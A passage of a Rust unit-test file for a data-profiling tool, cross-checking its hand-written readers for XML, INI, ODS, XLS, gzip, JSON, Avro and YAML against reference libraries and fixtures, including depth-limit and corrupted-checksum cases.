        if obj.is_empty() {
            JsonValue::Null
        } else {
            JsonValue::Object(obj)
        }
    }

    let content = std::fs::read_to_string(path).unwrap();
    let root = xmltree::Element::parse(content.as_bytes()).unwrap();
    let child_elements: Vec<&xmltree::Element> = root
        .children
        .iter()
        .filter_map(|n| match n {
            XMLNode::Element(el) => Some(el),
            _ => None,
        })
        .collect();
    let homogeneous = child_elements.len() > 1
        && child_elements
            .iter()
            .all(|e| e.name == child_elements[0].name);

    let mut records: Vec<json_support::Map> = Vec::new();
    if homogeneous {
        for el in child_elements {
            match to_json(el) {
                JsonValue::Object(m) => records.push(m),
                other => {
                    let mut m = json_support::Map::new();
                    m.insert("#text".to_string(), other);
                    records.push(m);
                }
            }
        }
    } else {
        match to_json(&root) {
            JsonValue::Object(m) => records.push(m),
            _ => panic!("xmltree root has neither attributes nor children"),
        }
    }
    profile_json_records(&records, n_samples)
}

/// Cross-verifies the hand-rolled XML parser against `xmltree`
/// itself on this project's own existing fixtures plus a dedicated
/// namespace-stress fixture (see `xml_support`'s own doc comment
/// for why namespace-prefix *stripping*, not full URI resolution,
/// is the deliberately-scoped target here) - a synthetic file
/// mixing a plain `<link>` with a namespaced `<atom:link>` and a
/// namespaced `xsi:type` attribute, modeled directly on a real
/// finding from this project's own real-world XML validation (a BBC
/// RSS feed mixing a plain `<link>` with an Atom-namespaced one
/// under the same flattened column - see docs/history's Dependency
/// footprint section).
#[cfg(feature = "xml")]
#[test]
fn xml_reader_matches_xmltree_output_exactly() {
    for f in [
        "tests/fixtures/sample.xml",
        "tests/fixtures/edge_unicode.xml",
        "tests/fixtures/edge_xml_namespaces.xml",
    ] {
        let path = Path::new(f);
        let mine = xml_support::columns_from_xml(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled parser failed: {e:?}"));
        let theirs = columns_from_xml_via_xmltree(path, 100);

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.ideal_type, t.ideal_type,
                "{f} col '{}': ideal_type",
                m.name
            );
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

#[cfg(feature = "ini")]
#[test]
fn ini_reader_matches_rust_ini_output_exactly() {
    for f in [
        "tests/fixtures/sample.ini",
        "tests/fixtures/type_detection.ini",
        "tests/fixtures/edge_ini_quoting_and_escapes.ini",
    ] {
        let text = std::fs::read_to_string(f)
            .unwrap_or_else(|e| panic!("{f}: failed to read fixture: {e}"));
        let mine_raw = ini_support::parse_ini(&text)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled parser failed: {e:?}"));
        let theirs_ini = ini::Ini::load_from_str(&text)
            .unwrap_or_else(|e| panic!("{f}: rust-ini failed: {e:?}"));

        let mine: ini_support::IniSections = mine_raw
            .into_iter()
            .filter(|(_, props)| !props.is_empty())
            .collect();
        let theirs: ini_support::IniSections = theirs_ini
            .iter()
            .filter(|(_, props)| !props.is_empty())
            .map(|(name, props)| {
                (
                    name.map(|s| s.to_string()),
                    props
                        .iter()
                        .map(|(k, v)| (k.to_string(), v.to_string()))
                        .collect(),
                )
            })
            .collect();
        assert_eq!(mine, theirs, "{f}: hand-rolled parser vs rust-ini mismatch");
    }
}

#[cfg(feature = "xlsx")]
#[test]
fn ods_reader_matches_calamine_output_exactly() {
    for f in ["tests/fixtures/sample.ods"] {
        let path = Path::new(f);
        let expected = columns_from_xlsx_calamine(path, None, 3)
            .unwrap_or_else(|e| panic!("{f} calamine: {e:?}"));
        let got = xlsx_support::columns_from_ods(path, None, 3)
            .unwrap_or_else(|e| panic!("{f} ods: {e:?}"));
        assert_eq!(got.len(), expected.len(), "{f}: sheet count");
        for ((got_name, got_cols), (exp_name, exp_cols)) in got.iter().zip(expected.iter()) {
            assert_eq!(got_name, exp_name, "{f}: sheet name");
            assert_eq!(
                got_cols.len(),
                exp_cols.len(),
                "{f} sheet '{exp_name}': column count"
            );
            for (gc, ec) in got_cols.iter().zip(exp_cols.iter()) {
                assert_eq!(gc.name, ec.name, "{f} sheet '{exp_name}': column name");
                assert_eq!(
                    gc.current_type, ec.current_type,
                    "{f} sheet '{exp_name}' col '{}': current_type",
                    ec.name
                );
                assert_eq!(
                    gc.ideal_type, ec.ideal_type,
                    "{f} sheet '{exp_name}' col '{}': ideal_type",
                    ec.name
                );
                assert_eq!(
                    gc.sample_values, ec.sample_values,
                    "{f} sheet '{exp_name}' col '{}': sample_values",
                    ec.name
                );
            }
        }
    }
}

// A real-scale pathological case: a trailing empty-row block using
// ODF's own row/column repeat compression at the format's actual
// maximum dimensions (1,048,573 repeated rows x 16,384 repeated
// columns - over 17 billion logical empty cells), the same shape a
// real LibreOffice-authored file routinely produces when padding a
// sheet out to its full size. Also covers a repeated *empty* cell
// sitting in the *middle* of a row with real data on both sides
// (verifying the gap doesn't misalign the columns after it).
// Finishing quickly at all is itself the correctness proof for the
// deferred/sparse handling - a naive eager expansion would either
// hang or exhaust memory well before this test's own timeout would
// even matter.
#[cfg(feature = "xlsx")]
#[test]
fn ods_reader_handles_a_real_scale_trailing_empty_row_block_without_blowing_up() {
    let path = Path::new("tests/fixtures/edge_ods_repeated_cells.ods");
    let table = xlsx_support::columns_from_ods(path, None, 3).unwrap();
    assert_eq!(table.len(), 1);
    let (name, cols) = &table[0];
    assert_eq!(name, "Sheet1");
    let id_col = cols.iter().find(|c| c.name == "id").unwrap();
    assert_eq!(id_col.sample_values, vec!["1", "2"]);
    assert_eq!(id_col.missing_pct, 0.0);
    let note_col = cols.iter().find(|c| c.name == "note").unwrap();
    assert_eq!(note_col.sample_values, vec!["first", "second"]);
    // The repeated empty cell between id and note lands on "name",
    // correctly missing for row 1 and correctly NOT misaligning "bob"
    // in row 2 onto the wrong column.
    let name_col = cols.iter().find(|c| c.name == "name").unwrap();
    assert_eq!(name_col.missing_pct, 50.0);
    assert_eq!(name_col.sample_values, vec!["bob"]);
}

#[cfg(feature = "xlsx")]
#[test]
fn cfb_reader_extracts_the_real_workbook_stream() {
    let mut cfb =
        xlsx_support::CfbFile::open(Path::new("tests/fixtures/type_detection_lo.xls")).unwrap();
    let workbook = cfb.read_stream("Workbook").unwrap();
    assert_eq!(workbook.len(), 2268);
    // The exact first 20 bytes, independently extracted in Python
    // from this same file (header/FAT/directory/mini-FAT/mini-stream
    // all walked manually, cross-checked twice after an initial
    // manual hex-transcription error in this test itself - not the
    // reader - was caught and fixed) before this reader was trusted -
    // starts with a BOF record (type 0x0809, len 16), the mandatory
    // first record of any valid BIFF8 stream.
    assert_eq!(
        &workbook[0..20],
        &[
            0x09, 0x08, 0x10, 0x00, 0x00, 0x06, 0x05, 0x00, 0xbb, 0x0d, 0xcc, 0x07, 0x00, 0x00,
            0x00, 0x00, 0x06, 0x00, 0x00, 0x00,
        ]
    );
}

// A real, sizable (3,000-row) gzip file, generated with the system
// `gzip` command specifically because that forces zlib's own encoder
// to reach for dynamic Huffman blocks (BTYPE 10) across multiple
// blocks and long length/distance matches, not just the trivial
// single-block case a smaller fixture would produce - see this
// format's own real-world-corpus-validation write-up in docs/history for
// the fuller verification this received (byte-exact diffed against
// Python's independent zlib/gzip modules across several more real
// files, including a 28MB/300,000-row one, before this was trusted).
#[test]
fn gzip_decompress_handles_a_real_multi_block_dynamic_huffman_file() {
    let bytes = include_bytes!("../tests/fixtures/edge_gzip_dynamic_huffman.csv.gz");
    let decompressed = gzip_decompress(&bytes[..]).unwrap();
    let text = String::from_utf8(decompressed).unwrap();
    let lines: Vec<&str> = text.lines().collect();
    assert_eq!(lines.len(), 3001); // header + 3,000 data rows
    assert_eq!(lines[0], "id,name,email,amount,active");
    assert_eq!(lines[1], "0,alice_0,alice0@example.com,0.00,True");
    assert_eq!(
        lines[3000],
        "2999,erin_2999,erin2999@example.com,5248.25,False"
    );
}

// FHCRC, FEXTRA, FNAME, and FCOMMENT all set at once - hand-built with
// Python's zlib/struct (see the fixture's own generation script in
// this project's history) rather than relying on the system `gzip`
// command, which never sets FEXTRA/FCOMMENT/FHCRC in practice. Proves
// every flag-gated skip branch in gzip_decompress, not just FNAME
// (which the dynamic-Huffman fixture above already exercises, since
// `gzip -k` always embeds the original filename by default).
#[test]
fn gzip_decompress_skips_every_optional_header_field() {
    let bytes = include_bytes!("../tests/fixtures/edge_gzip_all_optional_header_fields.csv.gz");
    let decompressed = gzip_decompress(&bytes[..]).unwrap();
    assert_eq!(
        decompressed,
        b"id,name,amount\n1,alice,10.50\n2,bob,20.25\n3,carol,30.75\n"
    );
}

// A single byte flipped inside sample.csv.gz's CRC32 footer field -
// real, structurally-valid gzip that decodes cleanly at the DEFLATE
// level, so only the checksum verification catches the corruption.
#[test]
fn gzip_decompress_rejects_a_corrupted_checksum() {
    let bytes = include_bytes!("../tests/fixtures/malformed_gzip_checksum.csv.gz");
    let err = gzip_decompress(&bytes[..]).unwrap_err();
    assert!(
        format!("{err:?}").contains("CRC32"),
        "expected a CRC32 mismatch error, got: {err:?}"
    );
}

/// RFC 1952 permits multiple gzip members concatenated back to back
/// in one stream, and every real decompressor concatenates their
/// outputs - a real gap this project's own reader had until the
/// Parquet GZIP codec's real-world corpus sweep found it
/// (`concatenated_gzip_members.parquet`, from `apache/parquet-
/// testing`, silently truncated to just its first member's data
/// before this fix). Constructed here from two copies of an existing
/// real fixture's own bytes back to back, rather than needing a new
/// committed fixture, since any two valid gzip streams concatenated
/// are themselves a valid multi-member stream.
#[test]
fn gzip_decompress_concatenates_every_member_not_just_the_first() {
    let bytes = include_bytes!("../tests/fixtures/sample.csv.gz");
    let once = gzip_decompress(&bytes[..]).unwrap();
    let mut doubled = bytes.to_vec();
    doubled.extend_from_slice(bytes);
    let twice = gzip_decompress(&doubled[..]).unwrap();
    let mut expected = once.clone();
    expected.extend_from_slice(&once);
    assert_eq!(twice, expected);
}

/// A genuinely empty (0-byte) input has no gzip member at all - the
/// multi-member fix above must not treat "nothing left to read" as a
/// valid empty stream when it happens *before* any member has been
/// read, only between members. Every real gzip decompressor errors on
/// this the same way.
#[test]
fn gzip_decompress_rejects_a_genuinely_empty_input() {
    let err = gzip_decompress(&b""[..]).unwrap_err();
    assert!(
        format!("{err:?}").contains("gzip header"),
        "expected a 'failed to read gzip header' error, got: {err:?}"
    );
}

#[test]
fn leading_zero_requires_a_second_digit() {
    assert!(has_leading_zero("02134"));
    assert!(has_leading_zero("00501"));
    assert!(!has_leading_zero("123"));
    assert!(!has_leading_zero("0")); // single char, nothing after the zero
    assert!(!has_leading_zero("0x")); // second byte isn't a digit
}

#[test]
fn date_format_must_match_every_value() {
    assert_eq!(
        matching_date_format(&["2024-01-15", "2024-12-31"]),
        Some("%Y-%m-%d")
    );
    // one value doesn't match any candidate format -> no format wins
    assert_eq!(matching_date_format(&["2024-01-15", "not-a-date"]), None);
}

#[test]
fn describe_kinds_reports_a_single_kind_plainly() {
    let mut counts = JsonKindCounts::default();
    counts.increment(JsonKind::Str);
    counts.increment(JsonKind::Str);
    counts.increment(JsonKind::Str);
    assert_eq!(describe_kinds(&counts), "String");
}

#[test]
fn describe_kinds_reports_mixed_kinds_with_sorted_counts() {
    let mut counts = JsonKindCounts::default();
    counts.increment(JsonKind::Str);
    counts.increment(JsonKind::Str);
    counts.increment(JsonKind::Bool);
    assert_eq!(describe_kinds(&counts), "mixed(String: 2, bool: 1)");
}

// profile_json_path is what every nested/array-of-objects format
// (JSON, Avro, MessagePack, TOML, YAML, CBOR, XML, and Parquet/Arrow's
// Struct/List/Map columns) shares for recursion - see docs/history's
// architecture section. These prove every leaf value it reaches,
// no matter how deeply nested, goes through the exact same precise
// suggest_ideal_type engine a top-level scalar column would - not just
// that flattening produces the right column names/shape (that
// narrower claim already has its own coverage via
// json_flattens_nested_object_and_array_of_objects and
// nested_arrays_and_objects_are_recursively_typed_at_every_leaf in
// tests/integration.rs).

// --- read_json_values: what shapes of top-level JSON does the reader
// accept, beyond "array of objects" / "JSON Lines of objects"? ---
// Found via a real-world sweep against nst/JSONTestSuite (a JSON
// parser conformance corpus, analogous to what the Pollock benchmark
// is for CSV): before these two fixes, only 13 of 95 valid-JSON test
// files were accepted - everything else (bare top-level scalars,
// arrays of scalars, a pretty-printed single object) was rejected
// with "expected an array of objects"/"expected one JSON object per
// line", even though every one of them is a real, valid JSON document
// with no ambiguity about what it contains. After both fixes: 95/95.

/// Collects the top-level value(s) `json_support::stream_top_level`
/// yields from `json_text` (fed as bytes, exercising the real
/// streaming path) - one entry for a single document, one per element
/// for a top-level array. An empty/whitespace-only input yields none.
fn read_values(json_text: &str) -> Vec<JsonValue> {
    if json_text.trim().is_empty() {
        return Vec::new();
    }
    let mut out = Vec::new();
    json_support::stream_top_level(json_text.as_bytes(), |v| {
        out.push(v);
        Ok(())
    })
    .unwrap();
    out
}

#[test]
fn stream_top_level_accepts_a_pretty_printed_single_object() {
    // A multi-line pretty-printed object is one top-level value,
    // scanned across newlines and handed to the parser whole.
    let values = read_values("{\n  \"a\": \"b\"\n}");
    assert_eq!(values, vec![json!({"a": "b"})]);
}

#[test]
fn columns_from_json_still_splits_a_genuine_multi_record_jsonl_stream() {
    // JSON Lines is now intercepted by columns_from_json (first line
    // parses whole on its own) and streamed record-by-record via
    // profile_json_lines_streaming, never routed through
    // read_json_values' single-document fallback - a 2-record stream
    // of objects must produce the profile_json_records shape (one
    // column per field, no `value.` prefix, no root row).
    let mut tmp = TempFile::new().unwrap();
    std::io::Write::write_all(&mut tmp, b"{\"a\":1}\n{\"a\":2}\n").unwrap();
    let cols = columns_from_json(tmp.path(), None, 3).unwrap();
    assert_eq!(cols.len(), 1);
    assert_eq!(cols[0].name, "a");
    assert_eq!(cols[0].ideal_type, "i64");
    assert_eq!(cols[0].row_count, 2);
}

#[test]
fn columns_from_json_accepts_a_top_level_array_of_scalars() {
    // Streamed element-by-element via stream_top_level; a bare scalar
    // array has no field names but is still one real column.
    let mut tmp = TempFile::new().unwrap();
    std::io::Write::write_all(&mut tmp, b"[1, 2, 3]").unwrap();
    let cols = columns_from_json(tmp.path(), None, 3).unwrap();
    assert_eq!(cols.len(), 1);
    assert_eq!(cols[0].name, "value");
    assert_eq!(cols[0].ideal_type, "i64");
    assert_eq!(cols[0].row_count, 3);
}

#[test]
fn columns_from_json_on_an_empty_file_falls_through_to_zero_records() {
    // An empty file isn't valid JSON, but must still land on the
    // "empty file -> zero records" contract rather than erroring.
    let tmp = TempFile::new().unwrap();
    assert!(columns_from_json(tmp.path(), None, 3).unwrap().is_empty());
}

#[test]
fn columns_from_json_top_level_scalar_array_becomes_one_value_column() {
    let mut tmp = TempFile::new().unwrap();
    std::io::Write::write_all(&mut tmp, b"[1, null, 3]").unwrap();
    let cols = columns_from_json(tmp.path(), None, 3).unwrap();
    assert_eq!(cols.len(), 1);
    assert_eq!(cols[0].name, "value");
    assert_eq!(cols[0].ideal_type, "i64");
    // total=3, non-null=2 -> 33.3% missing; proves the null wasn't
    // silently dropped from the missing-% accounting the way it would
    // be if `values` weren't filtered before reaching profile_json_path.
    assert!((cols[0].missing_pct - 33.3).abs() < 0.01);
}

#[test]
fn profile_json_path_types_a_plain_array_of_scalars_precisely() {
    let uuids = json!([
        "a4d1e6b0-1111-4a1a-9a1a-000000000001",
        "a4d1e6b0-1111-4a1a-9a1a-000000000002"
    ]);
    let profiles = profile_json_path("tags".to_string(), 1, vec![&uuids], 3);
    assert_eq!(profiles.len(), 1); // no nested object fields to recurse into
    assert_eq!(profiles[0].current_type, "Vec<String>");
    assert_eq!(profiles[0].ideal_type, "Vec<UUID>");
}

#[test]
fn profile_json_path_types_every_field_of_an_array_of_objects() {
    let events = json!([
        {"user_email": "alice@example.com", "amount": 50},
        {"user_email": "bob@example.com", "amount": 75}
    ]);
    let profiles = profile_json_path("events".to_string(), 1, vec![&events], 3);

    let email = profiles
        .iter()
        .find(|c| c.name == "events.user_email")
        .expect("events.user_email column missing");
    assert_eq!(email.ideal_type, "Email");

    let amount = profiles
        .iter()
        .find(|c| c.name == "events.amount")
        .expect("events.amount column missing");
    assert_eq!(amount.ideal_type, "i64");
}

#[test]
fn profile_json_path_populates_numeric_stats_for_a_scalar_numeric_field() {
    let events = json!([
        {"user_email": "alice@example.com", "amount": 50},
        {"user_email": "bob@example.com", "amount": 75}
    ]);
    let profiles = profile_json_path("events".to_string(), 1, vec![&events], 3);

    let amount = profiles
        .iter()
        .find(|c| c.name == "events.amount")
        .expect("events.amount column missing");
    let stats = amount
        .numeric_stats
        .as_ref()
        .expect("numeric column should carry stats");
    assert_eq!(stats.count, 2);
    assert_eq!(stats.min, 50.0);
    assert_eq!(stats.max, 75.0);
    assert_eq!(stats.mean, 62.5);

    // A non-numeric field alongside it must stay `None`.
    let email = profiles
        .iter()
        .find(|c| c.name == "events.user_email")
        .expect("events.user_email column missing");
    assert!(email.numeric_stats.is_none());
}

#[test]
fn profile_json_path_populates_numeric_stats_across_a_pooled_array_of_numbers() {
    // A `tags`-shaped array of plain numbers, pooled the same way a
    // repeated scalar array already is for `ideal_type`/`sample_values`
    // - stats must reflect every leaf value across every record's own
    // array, not just the first.
    let scores_a = json!([10, 20]);
    let scores_b = json!([30]);
    let profiles = profile_json_path("scores".to_string(), 2, vec![&scores_a, &scores_b], 3);
    assert_eq!(profiles.len(), 1);
    assert_eq!(profiles[0].ideal_type, "Vec<i64>");
    let stats = profiles[0]
        .numeric_stats
        .as_ref()
        .expect("pooled numeric array should carry stats");
    assert_eq!(stats.count, 3);
    assert_eq!(stats.min, 10.0);
    assert_eq!(stats.max, 30.0);
    assert_eq!(stats.mean, 20.0);
}

#[test]
fn profile_json_path_resolves_a_leaf_three_levels_deep() {
    // object -> object -> array of objects -> leaf
    let deep = json!({"outer": {"inner_list": [{"score": 1}, {"score": 2}]}});
    let profiles = profile_json_path("deep".to_string(), 1, vec![&deep], 3);

    let score = profiles
        .iter()
        .find(|c| c.name == "deep.outer.inner_list.score")
        .expect("deep.outer.inner_list.score column missing");
    assert_eq!(score.ideal_type, "i64");
}

#[test]
fn profile_json_path_does_not_overclaim_a_precise_type_for_a_scalar_and_object_mix() {
    // An array mixing raw scalars with objects can't honestly claim one
    // precise scalar type for the whole column - some elements are
    // structurally objects, not scalars at all. This is the same "no
    // partial credit" rule suggest_ideal_type's .all(...) checks
    // already apply everywhere else in this file (e.g. a "mostly
    // UUID" column isn't a trustworthy UUID column) - not a gap. The
    // object portion is still recursed into and typed normally.
    let mixed = json!([1, 2, {"x": 1}]);
    let profiles = profile_json_path("mixed_list".to_string(), 1, vec![&mixed], 3);

    let root = &profiles[0];
    assert_eq!(root.ideal_type, "Vec<String>");
    assert!(root.notes.contains("mix of scalars and objects"));

    let x = profiles
        .iter()
        .find(|c| c.name == "mixed_list.x")
        .expect("mixed_list.x column missing");
    assert_eq!(x.ideal_type, "i64");
}

/// `bucket_object_fields` (shared by `profile_json_path`'s own nested-
/// object recursion and `profile_json_records`'s top-level column
/// extraction - see its own doc comment for the performance history
/// behind why it exists) groups every object's fields by key in one
/// pass rather than one pass per key. Locks in the two things that
/// pass has to get right that a naive "for each key, rescan every
/// object" loop already got right by construction: first-seen key
/// order across objects with *different* key sets (not just
/// identical ones - `b` only appears starting from the second
/// object), and a key present but always null across every object
/// still producing a real (if empty) entry rather than silently
/// disappearing.
#[test]
fn bucket_object_fields_preserves_order_across_differing_keys_and_keeps_always_null_columns() {
    let a = json!({"a": 1, "c": null});
    let b = json!({"b": 2, "a": 3, "c": null});
    let JsonValue::Object(oa) = &a else {
        unreachable!()
    };
    let JsonValue::Object(ob) = &b else {
        unreachable!()
    };
    let buckets = bucket_object_fields([oa, ob]);
    let names: Vec<&str> = buckets.iter().map(|(k, _)| k.as_str()).collect();
    assert_eq!(names, vec!["a", "c", "b"]);

    let a_values = &buckets.iter().find(|(k, _)| k == "a").unwrap().1;
    assert_eq!(a_values.len(), 2);
    let c_values = &buckets.iter().find(|(k, _)| k == "c").unwrap().1;
    assert!(
        c_values.is_empty(),
        "an always-null key should still get an entry, just with an empty bucket"
    );
    let b_values = &buckets.iter().find(|(k, _)| k == "b").unwrap().1;
    assert_eq!(b_values.len(), 1);
}

/// The actual real-world finding this function exists to fix (see
/// docs/history's "Performance" section): a naive per-key rescan costs
/// `O(distinct_keys * objects * fields_per_object)`, which stays fast
/// enough to not notice at a handful of fields but gets measurably
/// worse as field count grows. This doesn't re-litigate the timing
/// (that's what `cargo bench` and BENCHMARKS.md are for, not a unit
/// test) - it proves correctness holds at a field count wide enough
/// that a regression back to the quadratic version would be a real,
/// user-visible problem, not just a micro-benchmark curiosity.
#[test]
fn bucket_object_fields_is_correct_on_a_wide_object() {
    let objects: Vec<JsonValue> = (0..20)
        .map(|row| {
            let mut m = json_support::Map::new();
            for field in 0..50 {
                m.insert(
                    format!("f{field}"),
                    JsonValue::from((row * 50 + field) as i64),
                );
            }
            JsonValue::Object(m)
        })
        .collect();
    let maps: Vec<&json_support::Map> = objects
        .iter()
        .map(|v| match v {
            JsonValue::Object(m) => m,
            _ => unreachable!(),
        })
        .collect();
    let buckets = bucket_object_fields(maps);
    assert_eq!(buckets.len(), 50);
    for (field, (name, values)) in buckets.iter().enumerate() {
        assert_eq!(*name, format!("f{field}"));
        assert_eq!(
            values.len(),
            20,
            "field {name} should have one value per row"
        );
        for (row, v) in values.iter().enumerate() {
            assert_eq!(**v, (row * 50 + field) as i64);
        }
    }
}

// xml_support's own recursive-descent parser carries an explicit depth
// counter (see that module's own doc comment for why this replaced a
// separate pre-parse scanner: xmltree has no recursion limit of its
// own, and a genuinely deep document reliably stack-overflowed the
// compiled binary before either guard existed, confirmed empirically
// at 50,000 levels of nesting, not assumed). These test the parser's
// depth guard directly, through the same public entry point
// `columns_from_xml` uses; deeply_nested_xml_fails_cleanly_instead_of_a_stack_overflow
// in tests/integration.rs proves the fix holds through the full binary.

#[cfg(feature = "xml")]
fn xml_doc_from_text(text: &str) -> Result<JsonValue> {
    let mut tmp = TempFile::new().unwrap();
    std::io::Write::write_all(&mut tmp, text.as_bytes()).unwrap();
    let cols = xml_support::columns_from_xml(tmp.path(), None, 1)?;
    // Just need to know parsing succeeded or failed - the exact
    // profiled columns aren't the point of these depth-guard tests.
    Ok(JsonValue::Array(
        cols.into_iter()
            .map(|c| JsonValue::String(c.name))
            .collect(),
    ))
}

#[cfg(feature = "xml")]
#[test]
fn xml_parser_rejects_a_document_past_the_depth_limit() {
    let deep = format!("<root>{}1{}</root>", "<a>".repeat(600), "</a>".repeat(600));
    let err = xml_doc_from_text(&deep).unwrap_err();
    assert!(
        format!("{err:?}").contains("nested XML elements"),
        "{err:?}"
    );
}

#[cfg(feature = "xml")]
#[test]
fn xml_parser_accepts_a_document_comfortably_under_the_depth_limit() {
    let shallow = format!("<root>{}1{}</root>", "<a>".repeat(50), "</a>".repeat(50));
    assert!(xml_doc_from_text(&shallow).is_ok());
}

#[cfg(feature = "xml")]
#[test]
fn xml_parser_ignores_angle_brackets_inside_comments_and_cdata_for_depth_purposes() {
    let noisy = format!(
        "<root><!-- {} --><item><![CDATA[{}]]></item></root>",
        "<a>".repeat(600),
        "<a>".repeat(600)
    );
    assert!(xml_doc_from_text(&noisy).is_ok());
}

#[cfg(feature = "xml")]
#[test]
fn xml_parser_does_not_count_self_closing_tags_as_adding_depth() {
    let wide = format!("<root>{}</root>", "<item/>".repeat(5000));
    assert!(xml_doc_from_text(&wide).is_ok());
}

// avro_support::bytes_to_decimal_string is what stands between Avro's
// decimal logical type and an unusable raw dump of its two's-complement
// bytes - found via exactly this kind of direct testing while checking
// whether cloud-platform-produced Avro files (Kinesis/Event Hubs/
// Pub-Sub, which lean on decimal for money/precise numeric fields)
// actually render correctly. Every case here was hand-verified against
// the digit-shifting logic before being relied on. Each unscaled value
// is passed as `i64::to_be_bytes()` - an 8-byte two's-complement
// encoding - since the function itself works on arbitrary-length
// two's-complement byte arrays, the same shape Avro's own `bytes`/
// `fixed`-encoded decimal values always are.

#[cfg(feature = "avro")]
#[test]
fn avro_decimal_to_string_places_the_decimal_point_correctly() {
    assert_eq!(
        avro_support::bytes_to_decimal_string(&12345i64.to_be_bytes(), 2),
        "123.45"
    );
    assert_eq!(
        avro_support::bytes_to_decimal_string(&(-100i64).to_be_bytes(), 2),
        "-1.00"
    );
    assert_eq!(
        avro_support::bytes_to_decimal_string(&100i64.to_be_bytes(), 0),
        "100"
    );
}

#[cfg(feature = "avro")]
#[test]
fn avro_decimal_to_string_zero_pads_a_magnitude_smaller_than_the_scale() {
    // unscaled=5, scale=2 must become "0.05", not "0.5" or ".05" - the
    // exact off-by-one a naive "just insert a dot N digits from the
    // right" implementation would get wrong on a short digit string.
    assert_eq!(
        avro_support::bytes_to_decimal_string(&5i64.to_be_bytes(), 2),
        "0.05"
    );
    assert_eq!(
        avro_support::bytes_to_decimal_string(&(-5i64).to_be_bytes(), 2),
        "-0.05"
    );
    assert_eq!(
        avro_support::bytes_to_decimal_string(&0i64.to_be_bytes(), 2),
        "0.00"
    );
}

// --- YAML: what shapes of top-level document does the reader accept,
// beyond "single mapping" / "sequence of mappings" / "multi-doc stream
// of mappings"? --- Found via a real-world sweep against
// yaml/yaml-test-suite (the YAML spec compliance corpus): before this
// fix, sniff-rs rejected any document/element that wasn't itself a
// mapping with "expected each YAML document/record to be a mapping",
// even for a top-level sequence of scalars or a bare scalar document -
// both real, valid YAML with no ambiguity about what they contain, the
// exact same class of gap the JSON reader had (see the JSON tests
// above and the design philosophy section in docs/history).

#[cfg(feature = "yaml")]
fn columns_from_yaml_text(yaml_text: &str) -> Vec<ColumnProfile> {
    let mut tmp = TempFile::new().unwrap();
    std::io::Write::write_all(&mut tmp, yaml_text.as_bytes()).unwrap();
    columns_from_yaml(tmp.path(), None, 3).unwrap()
}

#[cfg(feature = "yaml")]
#[test]
fn columns_from_yaml_accepts_a_top_level_sequence_of_scalars() {
    let cols = columns_from_yaml_text("- 1\n- 2\n- 3\n");
    assert_eq!(cols.len(), 1);
    assert_eq!(cols[0].name, "value");
    assert_eq!(cols[0].ideal_type, "i64");
}

#[cfg(feature = "yaml")]
#[test]
fn columns_from_yaml_accepts_a_bare_scalar_document() {
    let cols = columns_from_yaml_text("just a plain scalar string\n");
    assert_eq!(cols.len(), 1);
    assert_eq!(cols[0].name, "value");
    assert_eq!(cols[0].current_type, "String");
}

#[cfg(feature = "yaml")]
#[test]
fn columns_from_yaml_still_reads_a_single_mapping_as_one_record() {
    // Must not regress the far more common shape - a single mapping
    // document still profiles as named columns, not a "value" column.
    // Column order isn't asserted here (serde_norway's Mapping doesn't
    // preserve YAML source order, a pre-existing, unrelated detail).
    let cols = columns_from_yaml_text("name: Alice\nage: 30\n");
    let mut names: Vec<&str> = cols.iter().map(|c| c.name.as_str()).collect();
    names.sort_unstable();
    assert_eq!(names, vec!["age", "name"]);
}

#[cfg(feature = "yaml")]
fn yaml_doc(text: &str) -> JsonValue {
    yaml_support::parse_yaml_documents(text).unwrap().remove(0)
}

#[cfg(feature = "yaml")]
fn yaml_stream_docs(text: &str) -> Vec<JsonValue> {
    let mut out = Vec::new();
    yaml_support::parse_yaml_documents_stream(text.as_bytes(), |d| {
        out.push(d);
        Ok(())
    })
    .unwrap();
    out
}

#[cfg(feature = "yaml")]
#[test]
fn parse_yaml_documents_stream_matches_the_whole_buffer_parse() {
    // Multi-doc with a directive, comments, blank lines, an inline
    // `--- x`, a `...` terminator, an indented single-mapping doc,
    // and CRLF line endings - the streaming line reader must produce
    // the same document trees as split_lines + the outer loop.
    for text in [
        "%YAML 1.2\n---\n# c\n\na: 1\n---\nb: [2, 3]\n...\n--- 42\n",
        "  x: 1\n  y:\n    - 2\n",
        "- 1\n- 2\n- 3\n",
        "one: 1\r\n---\r\ntwo: 2\r\n",
        "\n\n\n",
        "--- ~\n---\n---\nlast: true\n",
    ] {
        assert_eq!(
            yaml_stream_docs(text),
            yaml_support::parse_yaml_documents(text).unwrap(),
            "mismatch for {text:?}"
        );
    }
}

#[cfg(feature = "yaml")]
#[test]
fn yaml_parser_handles_nested_block_mappings_and_sequences() {
    let v = yaml_doc("a:\n  b:\n    - 1\n    - 2\n  c: 3\n");
    assert_eq!(v, json!({"a": {"b": [1, 2], "c": 3}}));
}

#[cfg(feature = "yaml")]
#[test]
fn yaml_parser_handles_an_inline_nested_mapping_after_a_dash() {
    let v = yaml_doc("- name: Alice\n  age: 30\n- name: Bob\n  age: 25\n");
    assert_eq!(
        v,
        json!([{"name": "Alice", "age": 30}, {"name": "Bob", "age": 25}])
    );
}

/// A real bug this parser's own real-world validation found (see
/// docs/history's Dependency footprint section): a block sequence
/// indented at the *same* level as its own key, not more - a real,
/// common style (found in an actual Kubernetes deployment manifest's
/// `containers:` field) that YAML explicitly permits as an exception
/// to the usual "children more indented than parent" rule.
#[cfg(feature = "yaml")]
#[test]
fn yaml_parser_handles_a_block_sequence_indented_the_same_as_its_own_key() {
    let v = yaml_doc("containers:\n- name: nginx\n  image: nginx:1.14.2\n");
    assert_eq!(
        v,
        json!({"containers": [{"name": "nginx", "image": "nginx:1.14.2"}]})
    );
}

#[cfg(feature = "yaml")]
#[test]
fn yaml_parser_handles_flow_collections_including_multi_line() {
    let v = yaml_doc("a: {b: 1, c: [1, 2, 3]}\n");
    assert_eq!(v, json!({"a": {"b": 1, "c": [1, 2, 3]}}));

    let v = yaml_doc("a: [1, 2,\n    3, 4]\n");
    assert_eq!(v, json!({"a": [1, 2, 3, 4]}));
}

/// A real bug found the same way: the block scalar's own body
